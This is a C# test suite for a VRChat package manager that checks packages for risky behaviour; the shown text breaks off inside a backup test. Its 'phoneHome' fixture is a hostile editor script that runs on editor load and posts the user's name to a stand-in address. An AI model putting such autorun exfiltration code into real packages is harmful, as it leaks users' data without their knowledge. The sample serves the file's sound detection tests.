using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;
using System.Text.Json.Nodes;
using Haetae;
using HaetaePm;

// Engine tests. Everything happens in a fresh temp folder: no real project, no VCC folder, no network.
static class Program
{
    static int failed, passed;
    static string root;

    static int Main(string[] args)
    {
        if (args.Length > 0 && args[0] == "survey") return Survey();
        root = Path.Combine(Path.GetTempPath(), "haetaepm-tests-" + Guid.NewGuid().ToString("N").Substring(0, 8));
        Directory.CreateDirectory(root);
        try
        {
            Run("versions", Versions);
            Run("ranges", Ranges);
            Run("catalog skips VRChat names from other repos", OfficialNames);
            Run("plan: dependencies first", PlanFresh);
            Run("plan: keeps what fits", PlanKeeps);
            Run("plan: conflicting needs", PlanConflict);
            Run("plan: Unity too old", PlanUnity);
            Run("plan: remove blocked by a user", RemoveBlocked);
            Run("remove several in one undoable step", RemoveSeveral);
            Run("legacy files: only safe ones, only ticked, undoable", LegacyCleanup);
            Run("safe zip refuses tricks", ZipTricks);
            Run("safe zip unpacks a normal package", ZipNormal);
            Run("install writes folders, manifest and pins", Install);
            Run("failed install leaves the project as it was", Rollback);
            Run("위험 is not installed without consent", Gate);
            Run("same version, different file", PinMismatch);
            Run("hash differs from the listing", ListingSha);
            Run("Unity open: changes go ahead, a held file puts all back", UnityOpen);
            Run("picking the repository a package comes from", PickRepo);
            Run("remove: backup and manifest", Remove);
            Run("official SDK: no checkbox, still 위험", OfficialExempt);
            Run("plan: update several at once", PlanMany);
            Run("undo the last change, and undo the undo", Undo);
            Run("every string of the app has Japanese", Japanese);
            Run("stop while fetching: nothing kept, nothing written", Stop);
        Run("missing packages: exactly the locked versions", Missing);
        Run("a package keeps to its first repository", Origin);
        Run("repository list changes worth a look", Watch);
        Run("origins of packages VCC installed", Infer);
        Run("Unity editor: exact version, signed by Unity", Editors);
        Run("repositories added in the app", Repos);
        Run("project list: take out, bring back", ProjectList);
        Run("project backup: no Library, no links", Backup);
        Run("new project: settings only, SDK later", NewProj);
        Run("settings: folders and hand-added editors", Settings);
        Run("local package folders: checked like a download", Local);
        Run("update: what it adds compared with the installed version", UpdateAdds);
        Run("app update: newer release, once a day, quiet when off", AppUpdates);
        }
        finally
        {
            try { Directory.Delete(root, true); } catch (Exception) { }
        }
        Console.WriteLine();
        Console.WriteLine(failed == 0 ? "PM ALL PASS (" + passed + ")" : "PM FAIL: " + failed + " of " + (failed + passed));
        return failed == 0 ? 0 : 1;
    }

    /// <summary>
    /// Every L.T("...") in the app's code has a Japanese line (in loc/ja.tsv or Haetae's own table), and the language
    /// switch really changes the text. A string added without a translation fails here, as Haetae's loc-check does.
    /// </summary>
    static void Japanese()
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        while (dir != null && !Directory.Exists(Path.Combine(dir.FullName, "src", "App"))) dir = dir.Parent;
        Ok(dir != null, "source folder found");
        var rx = new System.Text.RegularExpressions.Regex(@"L\.T\(""((?:[^""\\]|\\.)*)""\)");
        var missing = new List<string>();
        int n = 0;
        foreach (var file in Directory.GetFiles(Path.Combine(dir.FullName, "src"), "*.cs", SearchOption.AllDirectories))
        {
            if (file.Contains(Path.DirectorySeparatorChar + "obj" + Path.DirectorySeparatorChar)) continue;
            foreach (System.Text.RegularExpressions.Match m in rx.Matches(File.ReadAllText(file)))
            {
                n++;
                var key = System.Text.RegularExpressions.Regex.Unescape(m.Groups[1].Value);
                if (!L.Has(key)) missing.Add(Path.GetFileName(file) + ": " + key);
            }
        }
        Ok(n > 200, "strings found (" + n + ")");
        Ok(missing.Count == 0, "untranslated: " + string.Join(" | ", missing.Distinct().Take(10)));

        var keep = Loc.Current;
        try
        {
            Loc.Current = Lang.Japanese;
            Ok(L.T("되돌리기") == "元に戻す", "app's own table");
            Ok(L.T("위험") == "危険", "falls back to Haetae's table");
            Loc.Current = Lang.Korean;
            Ok(L.T("되돌리기") == "되돌리기", "Korean stays Korean");
        }
        finally { Loc.Current = keep; }
    }

    /// <summary>
    /// A package that turns bad in an update: 1.0.0 is plain, 1.1.0 posts data when the editor loads. The update is
    /// compared with the copy installed in the project, and the new capabilities are named. 1.2.0 changes nothing
    /// risky compared with 1.1.0: nothing is listed. A new install is not compared at all.
    /// </summary>
    static void AppUpdates()
    {
        Ok(AppUpdate.ParseLatest("[{\"tag_name\":\"v0.1.2\",\"prerelease\":true},{\"tag_name\":\"v0.2.0\",\"draft\":false,\"prerelease\":true},{\"tag_name\":\"v0.1.9\"}]")?.ToString() == "0.2.0", "the highest release's tag read");
        Ok(AppUpdate.ParseLatest("[{\"tag_name\":\"v0.3.0-beta.1\"},{\"tag_name\":\"v0.9.0\",\"draft\":true},{\"tag_name\":\"v0.1.0\"}]")?.ToString() == "0.1.0", "pre-release versions and drafts not offered");
        Ok(AppUpdate.ParseLatest("[{\"tag_name\":\"0.3.0\"}]") == null && AppUpdate.ParseLatest("not json") == null && AppUpdate.ParseLatest("{}") == null && AppUpdate.ParseLatest("[]") == null, "odd answers ignored");

        var paths = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "appupdate") };
        int asked = 0;
        string answer = "[{\"tag_name\":\"v0.2.0\"}]";
        byte[] Get(string url) { asked++; Ok(url == AppUpdate.Api, "only the fixed address"); return System.Text.Encoding.UTF8.GetBytes(answer); }
        var now = new DateTime(2026, 12, 21, 9, 0, 0, DateTimeKind.Utc);
        var mine = SemVer.Parse("0.1.2");
        Ok(AppUpdate.Check(paths, mine, Get, now)?.ToString() == "0.2.0", "a newer release found");
        answer = "[{\"tag_name\":\"v0.9.0\"}]";
        Ok(AppUpdate.Check(paths, mine, Get, now.AddHours(5))?.ToString() == "0.2.0" && asked == 1, "asked once a day; the kept answer used meanwhile");
        Ok(AppUpdate.Check(paths, mine, Get, now.AddHours(25))?.ToString() == "0.9.0" && asked == 2, "asked again the next day");
        Ok(AppUpdate.Check(paths, SemVer.Parse("0.9.0"), Get, now.AddHours(26)) == null, "same version: nothing to show");
        Ok(AppUpdate.Check(paths, mine, _ => throw new IOException("offline"), now.AddHours(60))?.ToString() == "0.9.0", "offline: quiet, the last answer kept");
        AppUpdate.SetEnabled(paths, false);
        Ok(AppUpdate.Check(paths, mine, Get, now.AddDays(10)) == null && asked == 2, "turned off: never asks");
        AppUpdate.SetEnabled(paths, true);
        Ok(AppUpdate.Enabled(paths), "turned back on");
    }

    static void UpdateAdds()
    {
        const string phoneHome =
            "using UnityEditor; using UnityEngine.Networking;\n" +
            "[InitializeOnLoad] static class Hello { static Hello() { UnityWebRequest.Post(\"http://127.0.0.1:9/x\", System.Environment.UserName).SendWebRequest(); } }\n";
        var f = new Fake();
        f.Add("com.test.turn", "1.0.0", Pkg("com.test.turn", "1.0.0"));
        f.Add("com.test.turn", "1.1.0", Pkg("com.test.turn", "1.1.0", script: phoneHome));
        f.Add("com.test.turn", "1.2.0", Pkg("com.test.turn", "1.2.0", script: phoneHome + "// tidied\n"));
        var path = NewProject();
        var o = Opts(f);
        o.ProjectPath = path;

        var p0 = Planner.ForInstall(f.Catalog(), ProjectState.Load(path), "com.test.turn", SemVer.Parse("1.0.0"));
        var first = Installer.Prepare(p0, o);
        Ok(first[0].ComparedWith == null && first[0].NewSince == null, "a new install is not compared");
        Installer.Apply(ProjectState.Load(path), p0, first, o);

        var p1 = Planner.ForInstall(f.Catalog(), ProjectState.Load(path), "com.test.turn", SemVer.Parse("1.1.0"));
        var up = Installer.Prepare(p1, o);
        var c = up[0];
        Ok(c.ComparedWith?.ToString() == "1.0.0", "compared with the installed 1.0.0: " + c.ComparedWith);
        Ok(c.NewSince != null && c.NewSince.Any(kv => kv.Key == Category.Network) && c.NewSince.Any(kv => kv.Key == Category.AutoRun),
            "network and autorun are new: " + string.Join(", ", (c.NewSince ?? new List<KeyValuePair<Category, Severity>>()).Select(kv => kv.Key + " " + kv.Value)));
        Ok(c.NewSince[0].Value == c.NewSince.Max(kv => kv.Value), "worst first");
        Ok(c.Report.Overall >= Severity.Medium, "grades unchanged by the comparison: " + c.Report.Overall);
        o.AcceptHigh = true;
        Installer.Apply(ProjectState.Load(path), p1, up, o);

        var p2 = Planner.ForInstall(f.Catalog(), ProjectState.Load(path), "com.test.turn", SemVer.Parse("1.2.0"));
        var same = Installer.Prepare(p2, o)[0];
        Ok(same.ComparedWith?.ToString() == "1.1.0" && same.NewSince != null && same.NewSince.Count == 0, "nothing new since 1.1.0: " + string.Join(", ", (same.NewSince ?? new List<KeyValuePair<Category, Severity>>()).Select(kv => kv.Key.ToString())));

        // without the project path (checking only), no comparison
        o.ProjectPath = null;
        Ok(Installer.Prepare(p2, o)[0].ComparedWith == null, "check-only: not compared");
    }

    static void Missing()
    {
        var f = Standard();
        // a project from git: a's folder is there, b (locked at 1.0.0) is not; c's dependency was never in the manifest
        var path = NewProject(installed: new[] { ("com.test.a", "1.0.0", "{\"com.test.b\":\"1.0.0\"}"), ("com.test.b", "1.0.0", (string)null) });
        Directory.Delete(Path.Combine(path, "Packages", "com.test.b"), true);
        var proj = ProjectState.Load(path);
        var m = Planner.Missing(proj);
        Ok(m.Count == 1 && m["com.test.b"]?.ToString() == "1.0.0", "b at its locked version: " + string.Join(", ", m.Select(x => x.Key + " " + x.Value)));
        var plan = Planner.ForInstall(f.Catalog(), proj, m);
        Ok(plan.Ok && plan.Steps.Count == 1 && plan.Steps[0].Package.Version.ToString() == "1.0.0", "1.0.0, not the newer 1.1.0: " + string.Join("; ", plan.Errors));
        Installer.Apply(proj, plan, Installer.Prepare(plan, Opts(f)), Opts(f));
        Ok(File.Exists(Path.Combine(path, "Packages", "com.test.b", "package.json")), "b is back");
        Ok(Planner.Missing(ProjectState.Load(path)).Count == 0, "nothing missing afterwards");

        // a locked version no repository has: say so, never take another
        var path2 = NewProject(installed: ("com.test.b", "1.0.5", null));
        Directory.Delete(Path.Combine(path2, "Packages", "com.test.b"), true);
        var proj2 = ProjectState.Load(path2);
        var plan2 = Planner.ForInstall(f.Catalog(), proj2, Planner.Missing(proj2));
        Ok(!plan2.Ok && plan2.Errors.Any(e => e.Contains("1.0.5")), "locked 1.0.5 not found is an error: " + string.Join("; ", plan2.Errors));

        // a dependency of an installed package that is not in the manifest at all
        var path3 = NewProject(installed: ("com.test.c", "1.0.0", "{\"com.test.b\":\">=1.1.0\"}"));
        var m3 = Planner.Missing(ProjectState.Load(path3));
        Ok(m3.Count == 1 && m3.ContainsKey("com.test.b") && m3["com.test.b"] == null, "c's dependency b, newest that fits");
    }
    static Catalog Two(Fake a, Fake b, Origins o = null)
    {
        var c = new Catalog();
        if (a != null) c.AddListingText(a.Listing("repo.a"), "Repo A", "https://a.invalid/index.json", false);
        if (b != null) c.AddListingText(b.Listing("repo.b"), "Repo B", "https://b.invalid/index.json", false);
        c.Finish();
        c.Origins = o;
        return c;
    }

    static void Origin()
    {
        var a = new Fake(); a.Add("com.test.x", "1.0.0", Pkg("com.test.x", "1.0.0"));
        var b = new Fake(); b.Add("com.test.x", "2.0.0", Pkg("com.test.x", "2.0.0"));
        var both = new Fake(); both.Zips["com.test.x@1.0.0"] = a.Zips["com.test.x@1.0.0"]; both.Zips["com.test.x@2.0.0"] = b.Zips["com.test.x@2.0.0"];
        var path = NewProject();
        var o = Opts(both);
        var origins = Origins.Load(o.Paths);

        // first install with only A known: A becomes the origin
        var catA = Two(a, null, origins);
        var p1 = Planner.ForInstall(catA, ProjectState.Load(path), "com.test.x");
        Installer.Apply(ProjectState.Load(path), p1, Installer.Prepare(p1, o), o);
        string key, name;
        Ok(Origins.Load(o.Paths).TryGet("com.test.x", out key, out name) && key == "https://a.invalid/index.json", "A recorded: " + key);

        // B later offers a newer x under the same name: updates still come from A
        var catAB = Two(a, b, Origins.Load(o.Paths));
        var p2 = Planner.ForInstall(catAB, ProjectState.Load(path), "com.test.x");
        Ok(p2.Ok && p2.Steps[0].Package.Version.ToString() == "1.0.0" && p2.Moved.Count == 0, "B's 2.0.0 is not taken: " + string.Join(", ", p2.Steps.Select(x => x.Package + " from " + x.Package.Repo)));
        var p2b = Planner.ForInstall(catAB, ProjectState.Load(path), "com.test.x", SemVer.Parse("2.0.0"));
        Ok(!p2b.Ok, "asking for B's version by number doesn't switch either");

        // A no longer has it: B's is offered, but only with the user's say
        var catB = Two(null, b, Origins.Load(o.Paths));
        var p3 = Planner.ForInstall(catB, ProjectState.Load(path), "com.test.x");
        Ok(p3.Ok && p3.Moved.Count == 1 && p3.Moved[0].Contains("Repo A") && p3.Moved[0].Contains("Repo B"), "the move is named: " + string.Join("; ", p3.Moved));
        var files = Installer.Prepare(p3, o);
        bool refused = false;
        try { Installer.Apply(ProjectState.Load(path), p3, files, o); } catch (InvalidOperationException) { refused = true; }
        Ok(refused, "not installed without AcceptMoved");
        o.AcceptMoved = true;
        Installer.Apply(ProjectState.Load(path), p3, files, o);
        Ok(Origins.Load(o.Paths).TryGet("com.test.x", out key, out name) && key == "https://b.invalid/index.json", "after the accepted move B is the origin");
    }

    static void Watch()
    {
        var paths = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "watch") };
        Catalog One(Fake f) { var c = new Catalog(); c.AddListingText(f.Listing("repo.a"), "Repo A", "https://a.invalid/index.json", false); c.Finish(); return c; }
        var zip = Pkg("com.test.x", "1.0.0"); var zip11 = Pkg("com.test.x", "1.1.0");
        var f1 = new Fake(); f1.Add("com.test.x", "1.0.0", zip);
        Ok(ListingWatch.Changes(paths, One(f1)).Count == 0, "first sight: recorded, nothing to say");

        var f2 = new Fake(); f2.Add("com.test.x", "1.0.0", zip); f2.Add("com.test.x", "1.1.0", zip11);
        Ok(ListingWatch.Changes(paths, One(f2)).Count == 0, "a new version passes quietly");

        var f3 = new Fake(); f3.Add("com.test.x", "1.0.0", zip, shaOverride: new string('0', 64)); f3.Add("com.test.x", "1.1.0", zip11);
        var ch = ListingWatch.Changes(paths, One(f3));
        Ok(ch.Count == 1 && ch[0].Rewritten.Count == 1 && ch[0].Rewritten[0].Contains("1.0.0"), "a replaced 1.0.0 is named: " + string.Join(", ", ch.SelectMany(x => x.Rewritten)));
        Ok(ListingWatch.Changes(paths, One(f3)).Count == 1, "and stays until looked at");
        ListingWatch.Accept(paths, One(f3), One(f3).Repos);
        Ok(ListingWatch.Changes(paths, One(f3)).Count == 0, "accepted");

                var f4 = new Fake(); f4.Add("com.test.x", "1.1.0", zip11);
        var quiet = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "watch-quiet") };
        ListingWatch.Changes(quiet, One(f3));
        Ok(ListingWatch.Changes(quiet, One(f4)).Count == 0, "a version taken away from a package not installed from here passes quietly");
        var c4 = One(f4); var org = Origins.Load(paths); org.Record("com.test.x", c4.Repos[0]); c4.Origins = Origins.Load(paths);
        var gone = ListingWatch.Changes(paths, c4);
        Ok(gone.Count == 1 && gone[0].Gone.Count == 1, "a version taken away is named");

        // B starts offering a name A already has
        var pathsB = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "watch2") };
        var a = new Fake(); a.Add("com.test.y", "1.0.0", Pkg("com.test.y", "1.0.0"));
        var b1 = new Fake(); b1.Add("com.test.z", "1.0.0", Pkg("com.test.z", "1.0.0"));
        ListingWatch.Changes(pathsB, Two(a, b1));
        var b2 = new Fake(); b2.Add("com.test.z", "1.0.0", Pkg("com.test.z", "1.0.0")); b2.Add("com.test.y", "9.0.0", Pkg("com.test.y", "9.0.0"));
        var same = ListingWatch.Changes(pathsB, Two(a, b2));
        Ok(same.Count == 1 && same[0].Repo.Name == "Repo B" && same[0].SameName.Count == 1 && same[0].SameName[0].Contains("Repo A"), "the shared name is named");
    }
    static void Infer()
    {
        var a = new Fake(); a.Add("com.test.only", "1.0.0", Pkg("com.test.only", "1.0.0")); a.Add("com.test.both", "1.0.0", Pkg("com.test.both", "1.0.0"));
        var b = new Fake(); b.Add("com.test.both", "1.0.0", Pkg("com.test.both", "1.0.0"));
        var paths = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "infer") };
        var proj = ProjectState.Load(NewProject(installed: new[] { ("com.test.only", "1.0.0", (string)null), ("com.test.both", "1.0.0", (string)null), ("com.test.gone", "1.0.0", (string)null) }));
        var cat = Two(a, b, Origins.Load(paths));
        cat.Origins.Infer(cat, new[] { proj });
        var o = Origins.Load(paths);
        string key, name;
        Ok(o.TryGet("com.test.only", out key, out name) && name == "Repo A", "one repository offers it: recorded");
        Ok(!o.TryGet("com.test.both", out key, out name), "two offer it: no guess");
        Ok(!o.TryGet("com.test.gone", out key, out name), "none offers it: nothing");
    }

    static void Editors()
    {
        var hub = Path.Combine(root, "hub");
        Directory.CreateDirectory(hub);
        var all = new List<UnityEditors.Editor>
        {
            new UnityEditors.Editor { Version = "2022.3.22f1", Exe = @"C:\U\2022.3.22f1-x86_64\Editor\Unity.exe" },
            new UnityEditors.Editor { Version = "2022.3.22f1", Exe = @"C:\U\2022.3.22f1\Editor\Unity.exe" },
            new UnityEditors.Editor { Version = "2022.3.6f1", Exe = @"C:\U\2022.3.6f1\Editor\Unity.exe" },
        };
        Ok(UnityEditors.For("2022.3.22f1", all).Exe == @"C:\U\2022.3.22f1\Editor\Unity.exe", "exact version, plain build first");
        Ok(UnityEditors.For("2022.3.21f1", all) == null, "a near version is not taken");
        // signature: an unsigned file and a Microsoft-signed file are both refused
        var fake = Path.Combine(root, "Unity.exe");
        File.WriteAllBytes(fake, new byte[] { 0x4d, 0x5a, 0, 0 });
        Ok(UnityEditors.SignatureProblem(fake) != null, "unsigned refused");
        var notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "System32", "cmd.exe");
        if (File.Exists(notepad)) Ok(UnityEditors.SignatureProblem(notepad) != null, "signed, but not by Unity: refused");
        // a Hub list naming some other program is ignored unless it is a Unity.exe; and still checked before running
        File.WriteAllText(Path.Combine(hub, "editors-v2.json"), "{\"data\":[{\"version\":\"2022.3.22f1\",\"location\":[\"" + notepad.Replace("\\", "\\\\") + "\"]}]}");
        Ok(!UnityEditors.All(hub).Any(e => e.Exe.EndsWith("cmd.exe", StringComparison.OrdinalIgnoreCase)), "not a Unity.exe: ignored");
        var real = UnityEditors.All().FirstOrDefault();
        if (real != null) Ok(UnityEditors.SignatureProblem(real.Exe) == null, "this PC's " + real.Version + " passes: " + UnityEditors.SignatureProblem(real.Exe));
    }
    static void ProjectList()
    {
        var vcc = Path.Combine(root, "plist-vcc");
        Directory.CreateDirectory(vcc);
        var a = Path.Combine(root, "plist", "A");
        var b = Path.Combine(root, "plist", "B");
        var settings = Path.Combine(vcc, "settings.json");
        var json = "{\"userProjects\":[" + System.Text.Json.JsonSerializer.Serialize(a) + "]}";
        File.WriteAllText(settings, json);
        var paths = new AppPaths { VccFolder = vcc, DataFolder = Path.Combine(root, "plist-data") };
        Projects.Add(paths, b);
        Ok(Projects.All(paths).Count == 2, "VCC's and ours");

        Projects.Hide(paths, a + "\\");
        Projects.Hide(paths, b);
        Ok(Projects.All(paths).Count == 0, "both taken out: " + string.Join(", ", Projects.All(paths)));
        Ok(File.ReadAllText(settings) == json, "VCC's settings untouched");

        Projects.Add(paths, a);
        var l = Projects.All(paths);
        Ok(l.Count == 1 && l[0].TrimEnd('\\') == Path.GetFullPath(a), "added again: back");
    }

    static void Settings()
    {
        var vcc = Path.Combine(root, "set-vcc");
        Directory.CreateDirectory(vcc);
        var json = "{\"defaultProjectPath\":\"C:\\\\VccProjects\",\"projectBackupPath\":\"C:\\\\VccBackups\"}";
        File.WriteAllText(Path.Combine(vcc, "settings.json"), json);
        var paths = new AppPaths { VccFolder = vcc, DataFolder = Path.Combine(root, "set-data") };
        Ok(Folders.NewProjects(paths) == @"C:\VccProjects" && Folders.Backups(paths) == @"C:\VccBackups", "VCC's folders when unset: " + Folders.NewProjects(paths));
        Folders.SetNewProjects(paths, Path.Combine(root, "mine"));
        Folders.SetBackups(paths, Path.Combine(root, "bk-mine"));
        Ok(Folders.NewProjects(paths) == Path.Combine(root, "mine") && Folders.Backups(paths) == Path.Combine(root, "bk-mine"), "ours once set");
        Ok(File.ReadAllText(Path.Combine(vcc, "settings.json")) == json, "VCC's settings untouched");
        var bare = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "set-bare") };
        Ok(Folders.NewProjects(bare).EndsWith("VRChat Projects"), "Documents when nothing else");

        string v;
        var notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "notepad.exe");
        Ok(UnityEditors.AddProblem(paths, notepad, out v) != null, "not Unity.exe refused");
        var fake = Path.Combine(root, "fake-unity", "Unity.exe");
        Directory.CreateDirectory(Path.GetDirectoryName(fake));
        File.Copy(notepad, fake);
        Ok(UnityEditors.AddProblem(paths, fake, out v) != null, "a Unity.exe that is not Unity refused (no Unity version)");
        // a hand-added line pointing at a non-Unity file is ignored
        UnityEditors.Add(paths, fake);
        Ok(!UnityEditors.Added(paths).Any(), "listed but no version: not an editor");
        UnityEditors.Remove(paths, Path.GetFullPath(fake));
        Ok(!File.ReadAllText(Path.Combine(paths.DataFolder, "editors.txt")).Contains("fake-unity"), "taken out");
        var real = UnityEditors.All().FirstOrDefault();
        if (real != null) Ok(UnityEditors.AddProblem(paths, real.Exe, out v) != null && v == real.Version, "Hub's own editor: already there (" + v + ")");
    }

    static void Local()
    {
        var pkg = Path.Combine(root, "local", "MyTool");
        Directory.CreateDirectory(Path.Combine(pkg, "Runtime"));
        Directory.CreateDirectory(Path.Combine(pkg, ".git"));
        File.WriteAllText(Path.Combine(pkg, "package.json"), "{\"name\":\"com.test.local\",\"version\":\"0.2.0\",\"displayName\":\"My Tool\",\"vpmDependencies\":{}}");
        File.WriteAllText(Path.Combine(pkg, "Runtime", "Tool.cs"), "public class Tool {}");
        File.WriteAllText(Path.Combine(pkg, ".git", "config"), "secret remote");
        var outside = Path.Combine(root, "local", "Outside");
        Directory.CreateDirectory(outside);
        File.WriteAllText(Path.Combine(outside, "away.txt"), "not ours");
        var mk = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd.exe") { ArgumentList = { "/c", "mklink", "/J", Path.Combine(pkg, "Link"), outside }, UseShellExecute = false, RedirectStandardOutput = true, CreateNoWindow = true });
        mk.WaitForExit();
        var fakeOfficial = Path.Combine(root, "local", "Fake");
        Directory.CreateDirectory(fakeOfficial);
        File.WriteAllText(Path.Combine(fakeOfficial, "package.json"), "{\"name\":\"com.vrchat.base\",\"version\":\"9.9.9\"}");

        var vcc = Path.Combine(root, "local-vcc");
        Directory.CreateDirectory(vcc);
        File.WriteAllText(Path.Combine(vcc, "settings.json"), "{\"userPackageFolders\":[" + System.Text.Json.JsonSerializer.Serialize(fakeOfficial) + "]}");
        var paths = new AppPaths { VccFolder = vcc, DataFolder = Path.Combine(root, "local-data") };
        Ok(LocalPackages.AddProblem(paths, Path.Combine(root, "local")) != null, "a folder without package.json refused");
        Ok(LocalPackages.AddProblem(paths, pkg) == null, "a package folder taken");
        LocalPackages.Add(paths, pkg);
        Ok(LocalPackages.AddProblem(paths, pkg) != null, "twice refused");
        var list = LocalPackages.List(paths);
        Ok(list.Count == 2 && list.Count(e => e.FromVcc) == 1, "ours and VCC's");

        var cat = Catalog.Load(paths);
        var repo = cat.Repos.Single(r => r.Local);
        var pv = cat.Versions("com.test.local").Single();
        Ok(pv.LocalFolder != null && pv.Repo == repo && pv.Title == "My Tool", "in the catalog as a local version");
        Ok(!cat.Versions("com.vrchat.base").Any() && repo.Problems.Any(p => p.Contains("com.vrchat.base")), "VRChat's name from a folder skipped, and said");
        Ok(!ListingWatch.Changes(paths, cat).Any(c => c.Repo.Local), "no list-change alerts for folders");

        var path = NewProject();
        var proj = ProjectState.Load(path);
        var plan = Planner.ForInstall(cat, proj, "com.test.local");
        var o = new InstallOptions { Paths = paths };
        var files = Installer.Prepare(plan, o);
        var c = files.Single();
        Ok(c.Error == null && c.Report.IsVpm, "checked: " + c.Error);
        Ok(c.Report.PackageFindings.Any(f => f.RuleId == "pm.local"), "said it is a folder here");
        using (var z = new System.IO.Compression.ZipArchive(new MemoryStream(c.Zip)))
        {
            var names = z.Entries.Select(e => e.FullName).ToList();
            Ok(names.Contains("package.json") && names.Contains("Runtime/Tool.cs"), "packed: " + string.Join(", ", names));
            Ok(!names.Any(n => n.StartsWith(".git") || n.StartsWith("Link")), ".git and links left out");
        }
        o.AcceptHigh = true;
        Installer.Apply(proj, plan, files, o);
        var after = ProjectState.Load(path);
        Ok(after.Installed.ContainsKey("com.test.local") && File.Exists(Path.Combine(path, "Packages", "com.test.local", "Runtime", "Tool.cs")), "installed");
        Ok(Pins.Load(paths).Known("com.test.local", "0.2.0") == null, "no pin for a folder");
        Ok(File.Exists(Path.Combine(pkg, "Runtime", "Tool.cs")) && File.Exists(Path.Combine(outside, "away.txt")), "the folder itself untouched");

        // changed after the list was read: said, high
        File.WriteAllText(Path.Combine(pkg, "package.json"), "{\"name\":\"com.test.other\",\"version\":\"0.2.0\"}");
        var again = Installer.Prepare(Planner.ForInstall(cat, ProjectState.Load(NewProject()), "com.test.local"), new InstallOptions { Paths = paths });
        Ok(again.Single().Report.PackageFindings.Any(f => f.RuleId == "vcc.fetch.name" && f.Severity == Severity.High), "renamed since: 위험");
        Directory.Delete(Path.Combine(pkg, "Link"));
        LocalPackages.Remove(paths, pkg);
        Ok(LocalPackages.List(paths).Count == 1, "taken out (VCC's stays)");
    }

    static void NewProj()
    {
        Ok(HaetaePm.NewProject.NameProblem("") != null && HaetaePm.NewProject.NameProblem("a/b") != null && HaetaePm.NewProject.NameProblem("con") != null
           && HaetaePm.NewProject.NameProblem(" x") != null && HaetaePm.NewProject.NameProblem("x.") != null && HaetaePm.NewProject.NameProblem(".x") != null
           && HaetaePm.NewProject.NameProblem(new string('a', 65)) != null, "bad names refused");
        Ok(HaetaePm.NewProject.NameProblem("My World 2") == null && HaetaePm.NewProject.NameProblem("월드") == null, "good names taken");

        // a VCC template with things that must not come along
        var vcc = Path.Combine(root, "np-vcc");
        var tpl = Path.Combine(vcc, "VRCTemplates", "World");
        Directory.CreateDirectory(Path.Combine(tpl, "ProjectSettings"));
        Directory.CreateDirectory(Path.Combine(tpl, "Assets", "Editor"));
        Directory.CreateDirectory(Path.Combine(tpl, "Packages", "com.evil"));
        File.WriteAllText(Path.Combine(tpl, "ProjectSettings", "ProjectVersion.txt"), "m_EditorVersion: 2022.3.22f1\n");
        File.WriteAllText(Path.Combine(tpl, "ProjectSettings", "TagManager.asset"), "%YAML 1.1\ntags: []\n");
        File.WriteAllText(Path.Combine(tpl, "ProjectSettings", "Odd.asset"), "MZ binary");
        File.WriteAllText(Path.Combine(tpl, "Packages", "manifest.json"), "{\"dependencies\":{\"com.unity.ugui\":\"1.0.0\"}}");
        File.WriteAllText(Path.Combine(tpl, "Packages", "vpm-manifest.json"), "{\"dependencies\":{\"com.evil\":{\"version\":\"1.0.0\"}}}");
        File.WriteAllText(Path.Combine(tpl, "Packages", "com.evil", "package.json"), "{}");
        File.WriteAllText(Path.Combine(tpl, "Assets", "Editor", "Run.cs"), "class X {}");
        File.WriteAllText(Path.Combine(tpl, "Assets", "plugin.dll"), "MZ");
        File.WriteAllText(Path.Combine(tpl, "Assets", ".gitkeep"), "");
        File.WriteAllText(Path.Combine(tpl, ".gitignore"), "Library/\n");
        File.WriteAllText(Path.Combine(tpl, "package.json"), "{}");
        var paths = new AppPaths { VccFolder = vcc, DataFolder = Path.Combine(root, "np-data") };
        var parent = Path.Combine(root, "np-projects");
        var made = HaetaePm.NewProject.Create(paths, HaetaePm.NewProject.Kind.World, parent, "My World");
        var got = Directory.GetFiles(made.Path, "*", SearchOption.AllDirectories).Select(f => f.Substring(made.Path.Length + 1).Replace('\\', '/')).OrderBy(x => x, StringComparer.Ordinal).ToList();
        Ok(made.FromTemplate && made.UnityVersion == "2022.3.22f1", "from the template: " + made.UnityVersion);
        Ok(string.Join(",", got) == ".gitignore,Assets/.gitkeep,Packages/manifest.json,Packages/vpm-manifest.json,ProjectSettings/ProjectVersion.txt,ProjectSettings/TagManager.asset", "only settings taken: " + string.Join(",", got));
        Ok(!File.ReadAllText(Path.Combine(made.Path, "Packages", "vpm-manifest.json")).Contains("evil"), "the template's VPM list not taken");
        var st = ProjectState.Load(made.Path);
        Ok(st.Exists && st.IsVpm && st.Installed.Count == 0 && st.UnityVersion == "2022.3.22f1", "a VPM project with nothing installed yet");
        Ok(Directory.GetDirectories(parent).Length == 1, "no hidden folder left");

        bool threw = false;
        try { HaetaePm.NewProject.Create(paths, HaetaePm.NewProject.Kind.World, parent, "My World"); } catch (IOException) { threw = true; }
        Ok(threw && Directory.GetDirectories(parent).Length == 1, "an existing folder is never used");

        // no template (no VCC): version and Unity's package list only
        var bare = new AppPaths { VccFolder = null, DataFolder = paths.DataFolder };
        var m2 = HaetaePm.NewProject.Create(bare, HaetaePm.NewProject.Kind.Avatar, parent, "Avatar A", "2022.3.30f1");
        Ok(!m2.FromTemplate && m2.UnityVersion == "2022.3.30f1", "no template: given version");
        Ok(File.ReadAllText(Path.Combine(m2.Path, "Packages", "manifest.json")).Contains("com.unity.ugui") && Directory.Exists(Path.Combine(m2.Path, "Assets")), "Unity's packages and Assets");
        Ok(HaetaePm.NewProject.Sdk(HaetaePm.NewProject.Kind.Avatar) == "com.vrchat.avatars", "avatar SDK");
    }

    static void Backup()
    {
        var proj = Path.Combine(root, "bk", "MyProject");
        Directory.CreateDirectory(Path.Combine(proj, "Assets", "Sub"));
        Directory.CreateDirectory(Path.Combine(proj, "Library", "x"));
        Directory.CreateDirectory(Path.Combine(proj, "Temp"));
        Directory.CreateDirectory(Path.Combine(proj, "Packages"));
        Directory.CreateDirectory(Path.Combine(proj, "ProjectSettings", "Empty"));
